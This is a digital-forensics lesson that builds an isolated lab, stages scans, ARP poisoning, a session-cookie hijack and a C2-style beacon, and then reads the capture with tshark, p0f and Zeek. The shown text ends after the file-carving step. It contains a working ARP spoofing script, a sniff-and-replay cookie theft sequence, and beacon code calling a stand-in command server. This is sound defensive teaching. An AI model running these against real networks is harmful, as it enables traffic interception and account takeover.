# Lesson 17.8: Security in captures

Module 17: Digital forensics · about 95 minutes · status: reviewed · facts checked 2026-12-02

## Why this matters

[Network forensics](17-06_network-forensics.md) (Lesson 17.6) asked what preserved network records could prove about one archive, and where the answer had to stay unknown. This lesson turns to captures that hold attacks: a port scan, a workstation tricked into sending its traffic through another machine, a session cookie used from a computer its owner never touched, and a program that checks in with an outside address every few seconds.

Each attack has a shape on the wire. Some shapes survive in every kind of record; others exist only in the full packets. Most networks keep connection logs and flow records for months but full packets for days, if at all. So the useful question isn't only "what happened?" but "which record still holds it?" You answer both here, with one capture and five tools that read it differently.

## Before you start

This lesson uses ideas from earlier lessons:

- ARP, the switch's MAC table, ARP spoofing and Dynamic ARP Inspection, from [Local networks and switching](../04_How_data_moves/04-03_switching.md) (Lesson 4.3).
- `tshark -r`, `-Y`, `-T fields`, expert information and `capinfos`, from [Wireshark and tshark in depth](../04_How_data_moves/04-07_wireshark-depth.md) (Lesson 4.7). That lesson also builds a namespace lab like this one; this lesson doesn't re-explain the `unshare` line or the here-documents. Exporting files from a capture with `--export-objects` is from [Capturing and reading packets](../04_How_data_moves/04-06_packet-capture.md) (Lesson 4.6).
- Installing Zeek, `conn.log`, `dns.log` and `zeek-cut`, and beaconing as an anomaly, from [Intrusion detection and prevention](../06_Network_defenses/06-06_ids-ips.md) (Lesson 6.6).
- Session cookies, how they get stolen and the controls that limit a stolen one, from [Session theft and network interception](../12_Threats_attacks_and_threat_modeling/12-03_session-theft.md) (Lesson 12.3).
- Originator and responder, and what a capture can and can't settle, from [Network forensics](17-06_network-forensics.md) (Lesson 17.6).

You need the WSL2 Ubuntu 24.04 terminal from Module 1 with Zeek installed as [Intrusion detection and prevention](../06_Network_defenses/06-06_ids-ips.md) (Lesson 6.6) did, or the Ubuntu lab guest (turn off its user namespace restriction for the session, as [Layers and encapsulation](../04_How_data_moves/04-01_network-layers.md) (Lesson 4.1) explains). `tshark`, `tcpdump` and `capinfos` came with Module 4. Install the rest. This changes the system and needs sudo and the network; do it in WSL2 or the lab guest only:

**Linux**
```
# Install Nmap, p0f, ngrep, tcpreplay, softflowd and nfdump
sudo apt install -y nmap p0f ngrep tcpreplay softflowd nfdump
```

Ubuntu's `nfdump` package also starts a collector service of its own (`nfcapd`, listening on UDP port 2055). This lesson runs its own collector and doesn't use it; `sudo systemctl disable --now nfdump` stops it.

Everything below runs inside throwaway namespaces with no route out, so the scans, the forged ARP replies and the replayed traffic never reach a real network. Keep it that way: as [Law, ethics and permission](../01_Security_orientation/01-04_law-and-ethics.md) (Lesson 1.4) explained, scanning or spoofing a network without written permission can be a crime. The outputs shown were captured in WSL2 Ubuntu 24.04 on December 2, 2026, with nmap 7.94SVN, p0f 3.09b, Zeek 8.0.11, tshark 4.2.2, ngrep 1.47, softflowd 1.1.0, nfdump 1.7.3 and tcpreplay 4.4.4.

You read Python in this lesson. [Reading Python and Bash scripts](../03_Linux_fundamentals/03-09_reading-python-and-bash-scripts.md) (Lesson 3.9) shows how.

## What you'll be able to do

- Tell a SYN scan from an Xmas scan and from a normal connection in a capture, and say what each answer from the target means.
- Fingerprint hosts passively with p0f, and say what its guess rests on and why it can be wrong.
- Find ARP poisoning and a replayed session cookie in a capture, and prove which machine forwarded which packet.
- Run Zeek on a capture and read `conn_state`, `history` and `http.log` for attacks, and measure a beacon's timing.
- Say what flow records keep and lose, search payloads with ngrep, carve files, and replay a capture into a sensor with tcpreplay.

## Scans, spoofing and stolen sessions in a capture

### The problem

Northstar's user LAN switch copies every frame to a sensor port. One afternoon three things happen on that LAN: something probes the portal server's ports, a workstation's ARP entry for its gateway changes, and rchen's portal session is used from a machine she never logged in from. The sensor's capture holds all three. You need to say which machine did what, and how sure the packets let you be.

### Worked example: building the lab

The lab is one switch (a bridge in namespace `sw`) with three ports: the workstation `ws` (10.20.30.70), a second machine `atk` (10.20.30.66) and the router's LAN port (10.20.30.1). Behind the router sit the portal server `srv` (10.20.40.10) and an address standing in for an outside command server, 198.51.100.20, from a range reserved for documentation. The capture runs on the bridge, so it sees every frame on the LAN, as a mirror port would. Each machine has a fixed MAC address ending in its host number, which makes the ARP evidence easy to read.

First, the five small programs. `portal.py` hands out a session cookie at login and shows the account page to any request that presents it, and prints a line per account request. `c2.py` and the two programs on the workstation, `beacon.py` and `heartbeat.py`, play a command server and the software that talks to it: regular check-ins over HTTP, and one connection held open with a few bytes a second. Nothing here is malware; they're a dozen lines each and do nothing but talk. `arpspoof.py` sends forged ARP replies, the attack from [Local networks and switching](../04_How_data_moves/04-03_switching.md) (Lesson 4.3).

**Linux**

```bash
# Make the lab folder and move into it
mkdir -p ~/m17lab/capture-security && cd ~/m17lab/capture-security
# Write portal.py: a web app on port 8080; POST /login sets a session cookie, GET /account needs it
cat > portal.py <<'PY'
import http.server, secrets
sessions = {}
class H(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        self.rfile.read(int(self.headers.get('Content-Length', 0)))
        sid = secrets.token_hex(8); sessions[sid] = 'rchen'
        self.reply(200, b'welcome rchen\n', 'session=' + sid)
    def do_GET(self):
        sid = (self.headers.get('Cookie') or '').replace('session=', '')
        user = sessions.get(sid)
        print(self.client_address[0], self.path, 'session', sid or '-', 'user', user or '-', flush=True)
        self.reply(200, b'account rchen: payroll access\n') if user else self.reply(403, b'log in first\n')
    def reply(self, code, body, cookie=None):
        self.send_response(code)
        if cookie: self.send_header('Set-Cookie', cookie)
        self.send_header('Content-Length', str(len(body))); self.end_headers(); self.wfile.write(body)
    def log_message(self, *a): pass
http.server.HTTPServer(('10.20.40.10', 8080), H).serve_forever()
PY
# Write c2.py: the lab's stand-in command server; answers check-ins on 8080 and holds heartbeat sessions on 4444
cat > c2.py <<'PY'
import http.server, socketserver, threading
class Beacon(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        self.rfile.read(int(self.headers.get('Content-Length', 0)))
        body = b'{"task": "sleep"}'
        self.send_response(200); self.send_header('Content-Length', str(len(body))); self.end_headers(); self.wfile.write(body)
    def log_message(self, *a): pass
class Heart(socketserver.BaseRequestHandler):
    def handle(self):
        while self.request.recv(64):
            self.request.sendall(b'ok\n')
threading.Thread(target=socketserver.ThreadingTCPServer(('198.51.100.20', 4444), Heart).serve_forever, daemon=True).start()
http.server.ThreadingHTTPServer(('198.51.100.20', 8080), Beacon).serve_forever()
PY
# Write beacon.py: check in N times, waiting INTERVAL seconds plus or minus JITTER (a fraction) between check-ins
cat > beacon.py <<'PY'
import random, sys, time, urllib.request
n, interval, jitter = int(sys.argv[1]), float(sys.argv[2]), float(sys.argv[3])
for i in range(n):
    req = urllib.request.Request('http://198.51.100.20:8080/api/v2/status', data=b'{"id": "ws-7f3a"}',
                                 headers={'User-Agent': 'UpdaterSvc/2.1'})
    urllib.request.urlopen(req).read()
    time.sleep(interval * (1 + random.uniform(-jitter, jitter)))
PY
# Write heartbeat.py: hold one connection open and send a few bytes every second, as a remote-access tool waits for commands
cat > heartbeat.py <<'PY'
import socket, sys, time
s = socket.create_connection(('198.51.100.20', 4444))
for i in range(int(sys.argv[1])):
    s.sendall(b'hb\n'); s.recv(64); time.sleep(1)
s.close()
PY
# Write arpspoof.py: send forged ARP replies to one host, claiming an IP address is at this machine's MAC (lab only)
cat > arpspoof.py <<'PY'
import socket, struct, sys, time
iface, target_ip, target_mac, claim_ip, count = sys.argv[1:6]
s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW); s.bind((iface, 0))
me, tm = s.getsockname()[4], bytes.fromhex(target_mac.replace(':', ''))
# ARP reply (opcode 2): "claim_ip is at me", addressed to the target
arp = struct.pack('!HHBBH6s4s6s4s', 1, 0x0800, 6, 4, 2, me, socket.inet_aton(claim_ip), tm, socket.inet_aton(target_ip))
for _ in range(int(count)):
    s.send(tm + me + b'\x08\x06' + arp); time.sleep(1)
PY
```

Next, the script that builds the network, then the incident itself. `nmap -sS` and `-sX` are the two scans this section reads; `-Pn` skips nmap's check that the host is up, `-n` turns off its name lookups, `--max-retries 1` limits how often it resends an unanswered probe, and `-g` fixes the source port so the scans' packets are easy to filter (real scans usually leave it to nmap). `atk` forwards packets once it has poisoned the workstation, so the workstation keeps working and notices nothing.

**Linux**

```bash
# Go to the lab folder
cd ~/m17lab/capture-security
# Write m17-sec-lab.sh (up to SH): build the lab, start the services, run the command given as arguments, stop the services
cat > m17-sec-lab.sh <<'SH'
#!/usr/bin/env bash
# A user LAN on a switch (namespace sw, bridge br0): ws 10.20.30.70, atk 10.20.30.66 and
# the router's LAN port 10.20.30.1. Behind the router: srv 10.20.40.10 (the portal) and
# 198.51.100.20 (the lab's stand-in command server, an extra address on srv).
# Fixed MAC addresses make the captures readable. IPv6 is off to keep them short.
# Run it inside unshare -rnm with an empty /run.
for n in sw ws atk rtr srv; do
  ip netns add $n; ip -n $n link set lo up
  ip netns exec $n sysctl -qw net.ipv6.conf.all.disable_ipv6=1 net.ipv6.conf.default.disable_ipv6=1
done
ip -n sw link add br0 type bridge; ip -n sw link set br0 up
ip link add ws0 netns ws address 02:00:00:00:30:70 type veth peer name p-ws netns sw
ip link add atk0 netns atk address 02:00:00:00:30:66 type veth peer name p-atk netns sw
ip link add r30 netns rtr address 02:00:00:00:30:01 type veth peer name p-rtr netns sw
ip link add srv0 netns srv type veth peer name r40 netns rtr
for p in p-ws p-atk p-rtr; do ip -n sw link set $p master br0 up; done
ip -n ws addr add 10.20.30.70/24 dev ws0; ip -n atk addr add 10.20.30.66/24 dev atk0
ip -n rtr addr add 10.20.30.1/24 dev r30; ip -n rtr addr add 10.20.40.1/24 dev r40
ip -n srv addr add 10.20.40.10/24 dev srv0; ip -n srv addr add 198.51.100.20/32 dev srv0
ip -n ws link set ws0 up; ip -n atk link set atk0 up; ip -n srv link set srv0 up
ip -n rtr link set r30 up; ip -n rtr link set r40 up
ip netns exec rtr sysctl -qw net.ipv4.ip_forward=1
# atk forwards what it receives, without ICMP redirects, so the only change ws sees is a MAC address
ip netns exec atk sysctl -qw net.ipv4.ip_forward=1 net.ipv4.conf.all.send_redirects=0 net.ipv4.conf.atk0.send_redirects=0
ip -n ws route add default via 10.20.30.1; ip -n atk route add default via 10.20.30.1
ip -n srv route add default via 10.20.40.1; ip -n rtr route add 198.51.100.20/32 via 10.20.40.10
ip netns exec srv python3 portal.py > portal.log 2>&1 &
ip netns exec srv python3 c2.py >/dev/null 2>&1 &
for p in 10.20.40.10:8080 198.51.100.20:8080 198.51.100.20:4444; do until ip netns exec srv ss -tln | grep -q "$p "; do sleep 0.2; done; done
"$@"
kill $(jobs -p) 2>/dev/null
wait
SH
```

**Linux**

```bash
# Go to the lab folder
cd ~/m17lab/capture-security
# Write incident.sh: capture at the switch while a normal login, two scans, ARP poisoning, a stolen session and a beacon happen
cat > incident.sh <<'SH'
ip netns exec sw tcpdump -Z root -i br0 -w incident.pcap 2>/dev/null & CAP=$!
sleep 2
UA='Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0'
# 1. Normal: rchen logs in from ws and opens the account page
ip netns exec ws curl -s -A "$UA" -c jar -d 'user=rchen' http://10.20.40.10:8080/login >/dev/null
ip netns exec ws curl -s -A "$UA" -b jar http://10.20.40.10:8080/account >/dev/null
# 2. atk scans the portal server: a SYN scan, then an Xmas scan (-g fixes the source port so you can find them)
ip netns exec atk nmap -sS -Pn -n -g 40000 --max-retries 1 -p 22,80,443,8080 10.20.40.10 > scan-syn.txt
ip netns exec atk nmap -sX -Pn -n -g 40001 --max-retries 1 -p 22,80,443,8080 10.20.40.10 > scan-xmas.txt
# 3. atk tells ws the gateway is at atk's MAC, sniffs what passes, and ws uses its session meanwhile
ip netns exec atk tcpdump -Z root -i atk0 -n -l -A 'tcp dst port 8080' > atk-sniff.txt 2>/dev/null & SNIFF=$!
ip netns exec atk python3 arpspoof.py atk0 10.20.30.70 02:00:00:00:30:70 10.20.30.1 6 & SPOOF=$!
sleep 3
ip netns exec ws curl -s -A "$UA" -b jar http://10.20.40.10:8080/account >/dev/null
wait $SPOOF; sleep 1; kill $SNIFF
# The poisoning has stopped; clear ws's ARP cache so it asks for the gateway again now rather than later
ip -n ws neigh flush dev ws0
# 4. atk replays the cookie it saw, from its own address
SID=$(grep -o 'session=[0-9a-f]*' atk-sniff.txt | head -1)
ip netns exec atk curl -s -b "$SID" http://10.20.40.10:8080/account > hijack.txt
# 5. Something on ws checks in with 198.51.100.20 ten times, about every 2 seconds, and holds a heartbeat session open
ip netns exec ws python3 heartbeat.py 15 & HB=$!
ip netns exec ws python3 beacon.py 10 2 0.2
wait $HB; sleep 1
kill $CAP; wait $CAP
SH
# Remove an earlier run's files, if any
rm -f incident.pcap scan-*.txt atk-sniff.txt hijack.txt jar portal.log
# In a throwaway namespace with an empty /run, build the lab and run incident.sh inside it (about 45 seconds)
unshare -rnm --propagation private bash -c 'mount -t tmpfs none /run && bash m17-sec-lab.sh bash incident.sh'
# What happened, as the tools on each machine saw it
cat scan-syn.txt scan-xmas.txt hijack.txt portal.log
```

```text
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-02 11:16 MST
Nmap scan report for 10.20.40.10
Host is up (0.000049s latency).

PORT     STATE  SERVICE
22/tcp   closed ssh
80/tcp   closed http
443/tcp  closed https
8080/tcp open   http-proxy

Nmap done: 1 IP address (1 host up) scanned in 0.08 seconds
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-02 11:16 MST
Nmap scan report for 10.20.40.10
Host is up (0.000011s latency).

PORT     STATE         SERVICE
22/tcp   closed        ssh
80/tcp   closed        http
443/tcp  closed        https
8080/tcp open|filtered http-proxy

Nmap done: 1 IP address (1 host up) scanned in 1.27 seconds
account rchen: payroll access
10.20.30.70 /account session ca924f8f143f6da8 user rchen
10.20.30.70 /account session ca924f8f143f6da8 user rchen
10.20.30.66 /account session ca924f8f143f6da8 user rchen
```

The Nmap report, the stolen page and the portal's own log say what happened from three machines' points of view. The rest of this section reads it from the capture alone, as the sensor would have to.

### SYN scans and Xmas scans

A **SYN scan** sends the first packet of a TCP handshake to each port and judges the port by the answer, without ever finishing a connection. nmap's documentation calls it half-open scanning: a SYN and ACK back means the port is open, a reset means it's closed, and no answer (or certain ICMP errors) means filtered. Read the scan's packets:

**Linux**

```bash
# Go to the lab folder
cd ~/m17lab/capture-security
# The SYN scan (source port 40000): each packet's direction, ports, flags and window, in time order
tshark -r incident.pcap -Y 'tcp.port == 40000' -T fields -e ip.src -e tcp.srcport -e tcp.dstport -e tcp.flags.str -e tcp.window_size_value
```

```text
10.20.30.66	40000	8080	··········S·	1024
10.20.40.10	8080	40000	·······A··S·	64240
10.20.30.66	40000	8080	·········R··	0
10.20.30.66	40000	80	··········S·	1024
10.20.40.10	80	40000	·······A·R··	0
10.20.30.66	40000	22	··········S·	1024
10.20.40.10	22	40000	·······A·R··	0
10.20.30.66	40000	443	··········S·	1024
10.20.40.10	443	40000	·······A·R··	0
```

Port 8080 answered SYN and ACK, and `atk` sent a reset at once instead of the ACK that would finish the handshake: open, and no connection for the server's application to log. The other three answered reset and ACK: closed. Two more marks of a scanner: every probe left from the same source port, and with a window of 1024, while the workstation's SYNs elsewhere in this capture carry a window of 64240 and a new source port for every connection. p0f, below, shows one more difference, in the options.

An **Xmas scan** sets FIN, PSH and URG together, a combination no normal connection sends. It relies on a rule in the TCP standard: RFC 9293 says a closed port answers any segment that isn't a reset with a reset, and a listening port drops a segment that has no SYN, RST or ACK. So a reset means closed and silence means open, or a firewall that dropped the probe; nmap reports that as `open|filtered`. nmap's documentation warns that some systems, Windows among them, answer every such probe with a reset, so every port looks closed.

**Linux**

```bash
# Go to the lab folder
cd ~/m17lab/capture-security
# The Xmas scan (source port 40001): the same columns
tshark -r incident.pcap -Y 'tcp.port == 40001' -T fields -e ip.src -e tcp.srcport -e tcp.dstport -e tcp.flags.str -e tcp.window_size_value
```

```text
10.20.30.66	40001	8080	······U·P··F	1024
10.20.30.66	40001	80	······U·P··F	1024
10.20.40.10	80	40001	·······A·R··	0
10.20.30.66	40001	443	······U·P··F	1024
10.20.40.10	443	40001	·······A·R··	0
10.20.30.66	40001	22	······U·P··F	1024
10.20.40.10	22	40001	·······A·R··	0
10.20.30.66	40001	8080	······U·P··F	1024
```

Three resets for the closed ports. Port 8080 got the probe twice (the one retry allowed) and never answered. Nmap could only say `open|filtered`. The capture adds what Nmap didn't use: seconds earlier the SYN scan got SYN and ACK from 8080, so this silence is far more likely an open port than a firewall.

### Passive fingerprinting with p0f

**Passive fingerprinting** names the system behind a connection from the packets it sends anyway, without sending it anything. p0f's SYN signatures, the ones used here, combine the TTL the sender probably started with, the window size, the maximum segment size and, most telling, which TCP options appear and in what order. It matches that signature against its database.

**Linux**

```bash
# Go to the lab folder
cd ~/m17lab/capture-security
# Run p0f over the capture (-r), writing its findings to p0f.log (-o); the screen output isn't needed
rm -f p0f.log && p0f -r incident.pcap -o p0f.log > /dev/null
# The SYN fingerprints, counted: client address (port removed), what p0f matched, the raw signature it read
grep 'mod=syn|' p0f.log | sed 's/^.*cli=//; s#/[0-9]*|#|#' | awk -F'|' '{print $1, $4, $7}' | sort | uniq -c
```

```text
      1 10.20.30.66 app=NMap SYN scan raw_sig=4:43+21:0:1460:1024,0:mss::0
      1 10.20.30.66 app=NMap SYN scan raw_sig=4:48+16:0:1460:1024,0:mss::0
      2 10.20.30.66 app=NMap SYN scan raw_sig=4:52+12:0:1460:1024,0:mss::0
      1 10.20.30.66 os=Linux 2.2.x-3.x raw_sig=4:64+0:0:1460:mss*44,10:mss,sok,ts,nop,ws:df,id+:0
     14 10.20.30.70 os=Linux 2.2.x-3.x raw_sig=4:64+0:0:1460:mss*44,10:mss,sok,ts,nop,ws:df,id+:0
```

Each `raw_sig` is `version:TTL:option length:MSS:window,scale:option layout:quirks:payload`. The Linux lines read: IPv4, seen with TTL 64 and estimated 0 hops away (`64+0`), MSS 1460, a window of 44 times the MSS with scaling 10, options `mss,sok,ts,nop,ws`, Don't Fragment set. p0f matched the scan probes to its `NMap SYN scan` signature: window 1024, MSS as the only option, and a TTL that changes from probe to probe; p0f's README notes that some tools set random TTLs. The same machine's ordinary `curl` connection fingerprints as plain Linux. A fingerprint describes a packet, not a machine.

Read the OS label with care. These machines run a 6.x Linux kernel, yet p0f says `Linux 2.2.x-3.x`: the signature file Ubuntu ships (`/etc/p0f/p0f.fp`) is dated April 2016, and its author notes the database is small. Use p0f for "this SYN came from a Linux stack" or "this came from a scanner", not for versions, and remember that nmap's probes show how far a sender can shape its own packets.

### ARP poisoning on the wire

[Local networks and switching](../04_How_data_moves/04-03_switching.md) (Lesson 4.3) explained ARP spoofing: forged replies make a host map someone else's IP address to the attacker's MAC. In a capture it has three marks. List every ARP reply and ask tshark's expert information about ARP:

**Linux**

```bash
# Go to the lab folder
cd ~/m17lab/capture-security
# Every ARP reply: sender MAC, the IP address it claims, who it was sent to
tshark -r incident.pcap -Y 'arp.opcode == 2' -T fields -e frame.number -e arp.src.hw_mac -e arp.src.proto_ipv4 -e eth.dst
# tshark's expert information on ARP: does it notice one address claimed by two MACs?
tshark -r incident.pcap -q -z expert,arp
```

```text
2	02:00:00:00:30:01	10.20.30.1	02:00:00:00:30:70
28	02:00:00:00:30:01	10.20.30.1	02:00:00:00:30:66
46	02:00:00:00:30:66	10.20.30.1	02:00:00:00:30:70
47	02:00:00:00:30:66	10.20.30.1	02:00:00:00:30:70
48	02:00:00:00:30:66	10.20.30.1	02:00:00:00:30:70
67	02:00:00:00:30:66	10.20.30.1	02:00:00:00:30:70
69	02:00:00:00:30:66	10.20.30.66	02:00:00:00:30:01
70	02:00:00:00:30:66	10.20.30.1	02:00:00:00:30:70
71	02:00:00:00:30:66	10.20.30.1	02:00:00:00:30:70
85	02:00:00:00:30:01	10.20.30.1	02:00:00:00:30:70

Warns (6)
=============
   Frequency      Group           Protocol  Summary
           6   Sequence           ARP/RARP  Duplicate IP address configured (10.20.30.1)
```

First mark: replies for 10.20.30.1 from two different MACs, the router's `:30:01` and `atk`'s `:30:66`. Second: `atk`'s replies arrive once a second, unrequested; a real ARP reply answers a request. tshark flags each conflicting reply as "Duplicate IP address configured". The last line shows the cure: after the workstation's cache was cleared it asked again, and the real router answered.

The third mark is what the poisoning was for. Follow the requests for the account page, including copies:

**Linux**

```bash
# Go to the lab folder
cd ~/m17lab/capture-security
# Every packet carrying a request for the account page, copies included: MACs, IP source, TTL, IP ID, cookie, browser
tshark -r incident.pcap -Y 'frame contains "GET /account"' -T fields -E header=y -e frame.number -e eth.src -e eth.dst -e ip.src -e ip.ttl -e ip.id -e http.cookie -e http.user_agent
```

```text
frame.number	eth.src	eth.dst	ip.src	ip.ttl	ip.id	http.cookie	http.user_agent
18	02:00:00:00:30:70	02:00:00:00:30:01	10.20.30.70	64	0x011f	session=ca924f8f143f6da8	Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0
54	02:00:00:00:30:70	02:00:00:00:30:66	10.20.30.70	64	0x6f91	session=ca924f8f143f6da8	Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0
55	02:00:00:00:30:66	02:00:00:00:30:01	10.20.30.70	63	0x6f91		
75	02:00:00:00:30:66	02:00:00:00:30:01	10.20.30.66	64	0xfbf1	session=ca924f8f143f6da8	curl/8.5.0
```

The first request went from the workstation's MAC straight to the router's. The second left the workstation addressed to `atk`'s MAC, and the next frame is the same packet (same IP ID) leaving `atk` for the router, with the TTL one lower. A host lowers the TTL only when it routes a packet on ([Reading protocols and troubleshooting with packets](../05_Core_network_services/05-08_packet-troubleshooting.md) (Lesson 5.8)), so `atk` was routing the workstation's traffic: an adversary-in-the-middle. tshark shows the second copy without its HTTP fields because it takes it for a retransmission.

### A stolen session

Session hijacking, as [Session theft and network interception](../12_Threats_attacks_and_threat_modeling/12-03_session-theft.md) (Lesson 12.3) described, is taking over a session someone else authenticated by presenting their session token. The last row above is the hijack: rchen's cookie, from 10.20.30.66, sent by `curl`, seconds after her own browser used it from 10.20.30.70. The portal's log in the first output shows it accepted all three. Nothing about the cookie was wrong; the server simply couldn't tell who sent it.

Three things gave it away, and each lives in a different record. The source address changed for one session: an application or proxy log can show that. The client software changed too, Firefox to curl: the same logs, if they keep the User-Agent. And the cookie crossed the LAN in plain HTTP, which is why `atk` could read it at all: only a full capture shows that. [Session theft and network interception](../12_Threats_attacks_and_threat_modeling/12-03_session-theft.md) (Lesson 12.3) covers the controls (TLS everywhere, Secure and HttpOnly cookies, binding sessions to devices), and Elective C's session replay pair runs the same attack against an identity provider.

![The lab capture's ARP poisoning: the workstation first sends straight to the router's MAC, then atk's unrequested ARP replies claim the router's address, so the next request goes to atk's MAC and leaves atk for the router with the same IP ID and a TTL one lower. Frame 75 replays rchen's session cookie from atk with curl.](assets/17-08-arp-poisoning.svg)

### Check your understanding

1. A capture shows one address sending SYNs to 900 ports of one server in two seconds, every one answered with reset and ACK except ports 22 and 443, which answered SYN and ACK and then got a reset from the sender. What happened, and what did the sender learn?
2. p0f labels a SYN from a laptop as Windows, but the laptop's owner says it runs Linux. Name two reasons p0f could be wrong.
3. Two packets in a capture have the same IP ID, source and destination; the first has TTL 128 and goes to MAC A, the second has TTL 127 and comes from MAC A. What does that prove about the machine with MAC A?

## Zeek logs, beacons, flows and replay

### The problem

A full capture of a busy LAN fills a disk in hours, so Northstar keeps it for two days. Zeek's logs stay for 90 days and the routers' flow records for a year. When the portal incident is noticed three weeks later, the packets are gone. Which of the afternoon's events can still be proven, and from what?

### Worked example: the capture through Zeek

[Intrusion detection and prevention](../06_Network_defenses/06-06_ids-ips.md) (Lesson 6.6) ran Zeek on a home capture and read `conn.log` and `dns.log`. Run it on the incident and look at every connection `atk` started. Zeek's `conn_state` sums up how a connection went; `history` lists what happened, one letter per event, uppercase from the originator and lowercase from the responder: `S` SYN, `h` SYN and ACK, `A` ACK, `D` data, `F` FIN, `R` reset (the full tables are in Zeek's `base/protocols/conn/main.zeek`).

**Linux**

```bash
# Make a folder for Zeek's logs and move into it
mkdir -p ~/m17lab/capture-security/zeek && cd ~/m17lab/capture-security/zeek
# Run Zeek on the capture (-r), without checking checksums (-C); it writes one log per protocol here
/opt/zeek/bin/zeek -C -r ../incident.pcap
# List the logs it wrote
ls
# Every connection from atk: responder port, the state Zeek gave it and its packet history
/opt/zeek/bin/zeek-cut id.orig_h id.resp_h id.resp_p conn_state history < conn.log | grep '^10.20.30.66' | sort -k3n
```

```text
conn.log
files.log
http.log
packet_filter.log
weird.log
10.20.30.66	10.20.40.10	22	REJ	Sr
10.20.30.66	10.20.40.10	22	RSTR	Fr
10.20.30.66	10.20.40.10	80	REJ	Sr
10.20.30.66	10.20.40.10	80	RSTR	Fr
10.20.30.66	10.20.40.10	443	REJ	Sr
10.20.30.66	10.20.40.10	443	RSTR	Fr
10.20.30.66	10.20.40.10	8080	RSTO	ShR
10.20.30.66	10.20.40.10	8080	SF	ShADadfF
10.20.30.66	10.20.40.10	8080	SH	FF
```

Every port that each scan probed survived as its own line. The two Xmas probes to 8080 share one. The SYN scan's closed ports are `REJ` ("connection attempt rejected", history `Sr`). Its open port is `RSTO`, history `ShR`: SYN, SYN and ACK, then the originator's reset, which Zeek's table describes as "originator aborted". The Xmas probes to closed ports are `RSTR` with `Fr`: a FIN from `atk`, a reset back. The unanswered Xmas probe to 8080 is `SH` with `FF`, two FINs and nothing back. `SH`'s description assumes a SYN came first, which didn't happen here; when the label and the history disagree, believe the history. Three weeks later, a burst of `REJ` lines from one address to many ports of one server, each lasting a moment, is the shape of a SYN scan; `Fr` and `FF` histories with no `S` are probes no normal client sends.

The stolen session survives too, in `http.log`:

**Linux**

```bash
# Go to Zeek's folder
cd ~/m17lab/capture-security/zeek
# Every HTTP request Zeek logged: client, server, method, URI, status and the browser it claims
/opt/zeek/bin/zeek-cut id.orig_h id.resp_h method uri status_code user_agent < http.log | sort | uniq -c
```

```text
      1 10.20.30.66	10.20.40.10	GET	/account	200	curl/8.5.0
      2 10.20.30.70	10.20.40.10	GET	/account	200	Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0
      1 10.20.30.70	10.20.40.10	POST	/login	200	Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0
     10 10.20.30.70	198.51.100.20	POST	/api/v2/status	200	UpdaterSvc/2.1
```

`http.log` keeps client, method, URI, status and User-Agent, so "the account page was served to 10.20.30.66 by `curl` after rchen used it from Firefox" is provable for 90 days. The cookie isn't there: the `#fields` line at the top of `http.log`, which names every column, has none for cookies, so tying the two requests to the same session needs the portal's own log.

### Worked example: a beacon and a held-open connection

The ten POSTs to `/api/v2/status` from one fixed User-Agent are the beacon. Beaconing, which [Intrusion detection and prevention](../06_Network_defenses/06-06_ids-ips.md) (Lesson 6.6) named, shows in `conn.log` as many short connections to one outside address at a steady rhythm; a remote-access tool that waits for commands shows as one long connection with little data each way. Measure both:

**Linux**

```bash
# Go to Zeek's folder
cd ~/m17lab/capture-security/zeek
# Connections to 198.51.100.20: start time, port, duration, bytes each way, state
/opt/zeek/bin/zeek-cut ts id.resp_h id.resp_p duration orig_bytes resp_bytes conn_state < conn.log | awk -F'\t' '$2 == "198.51.100.20"' > c2-conns.txt
# The long one (port 4444), then how many short ones (port 8080)
awk -F'\t' '$3 == 4444' c2-conns.txt; awk -F'\t' '$3 == 8080' c2-conns.txt | wc -l
# Run the Python below: the gaps between check-ins on 8080, their mean, and how much they vary (coefficient of variation)
python3 - <<'PY'
import statistics
ts = sorted(float(l.split('\t')[0]) for l in open('c2-conns.txt') if l.split('\t')[2] == '8080')
gaps = [b - a for a, b in zip(ts, ts[1:])]
m = statistics.mean(gaps)
print('gaps', ' '.join('%.2f' % g for g in gaps))
print('mean %.2f s, stdev %.2f s, CV %.2f' % (m, statistics.stdev(gaps), statistics.stdev(gaps) / m))
PY
```

```text
1796235405.649071	198.51.100.20	4444	14.490540	45	45	SF
10
gaps 1.92 1.43 1.65 2.15 2.03 1.62 1.90 2.12 2.03
mean 1.87 s, stdev 0.25 s, CV 0.13
```

The long connection lasted about 15 seconds and moved 45 bytes each way. The check-ins came about every 2 seconds. The coefficient of variation (standard deviation divided by mean) is small, as a program's timer produces; people browsing don't click that evenly. A single odd gap, such as a pause or a restart, moves a coefficient of variation a lot, which is why Elective C's DNS beacon pair builds its detector on gaps near the median instead. A real beacon may wait minutes or hours between check-ins ([Intrusion detection and prevention](../06_Network_defenses/06-06_ids-ips.md) (Lesson 6.6)'s example was every five minutes), so detection needs days of logs, which is exactly what `conn.log` keeps.

### Carving files: tshark, Zeek and NetworkMiner

NetworkMiner, from Netresec, is a Windows tool (it runs on Linux through Mono) that reads a capture and sorts what it finds into tabs: hosts, files, images, credentials, and certificates from TLS handshakes; it can't see inside encrypted content. The free edition does the parsing and extraction; Netresec sells a professional edition with more. You can do its central job, carving files out of plain-text protocols, with tools you already have:

**Linux**

```bash
# Go to the lab folder
cd ~/m17lab/capture-security
# Carve every object sent over plain HTTP into a folder, as NetworkMiner's Files tab does
rm -rf objects && tshark -r incident.pcap -q --export-objects http,objects
# How many objects, then each distinct content (same SHA-256) with how many copies
ls objects | wc -l; sha256sum objects/* | awk '{print substr($1, 1, 16)}' | sort | uniq -c
# Zeek's record of the same files: protocol, type and size, counted
/opt/zeek/bin/zeek-cut source mime_type seen_bytes < zeek/files.log | sort | uniq -c
```

```text
25
      3 2faeefa6c6e2e935
      1 4eef7462c2b54399
      1 83e16c83a24e4d35
     10 8452ef224ba6e366
     10 eb16a67d137fb38e
     20 HTTP	text/json	17
      1 HTTP	text/plain	10
      1 HTTP	text/plain	14
      3 HTTP	text/plain	30
```

